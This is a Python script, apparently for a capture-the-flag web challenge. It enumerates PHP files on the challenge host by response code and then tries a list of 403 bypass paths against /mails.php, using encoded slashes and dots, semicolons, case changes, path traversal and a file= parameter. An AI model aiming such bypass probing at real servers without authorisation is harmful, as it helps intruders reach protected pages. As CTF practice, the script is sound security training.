"""Enumerate existing .php files (403 = exists, 200 {"status":"ok"} = catch-all) and try bypasses."""

from __future__ import annotations

import time
import urllib.error
import urllib.request

BASE = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"

NAMES = """index login logout register profile forgot reset export admin mail mails mailbox inbox outbox
send smtp emails email message messages read readmail show view viewmail list users user db database
config settings api test debug info health status robots sitemap assets upload uploads files download
flag flags check verify confirm account accounts manage manager dashboard panel console""".split()


def probe(path: str) -> tuple[int, int]:
    for _ in range(4):
        try:
            req = urllib.request.Request(BASE + path)
            req.add_header("User-Agent", "Mozilla/5.0")
            with urllib.request.urlopen(req, timeout=10) as resp:
                body = resp.read()
                return resp.status, len(body)
        except urllib.error.HTTPError as exc:
            return exc.code, len(exc.read())
        except Exception:
            time.sleep(2)
    return -1, 0


print("== existing php files (403) ==")
for name in NAMES:
    status, size = probe(f"/{name}.php")
    if status == 403:
        print(f"  /{name}.php")
    time.sleep(0.15)

print("== bypass attempts on /mails.php ==")
for path in [
    "/mails.php/",
    "/mails.php/.",
    "/mails.php/a",
    "/mails.php%2f",
    "/mails.php%252f",
    "/mails.php;",
    "/mails.php;.css",
    "/mails.php.",
    "/mails.php%20",
    "/MAILS.php",
    "/Mails.php",
    "/mails%2Ephp",
    "/mails%252Ephp",
    "/./mails.php",
    "/x/../mails.php",
    "/index.php/mails.php",
    "/index.php?file=mails.php",
    "/mails.php?code=x",
]:
    status, size = probe(path)
    print(f"  {path:26} {status} {size}")
    time.sleep(0.2)
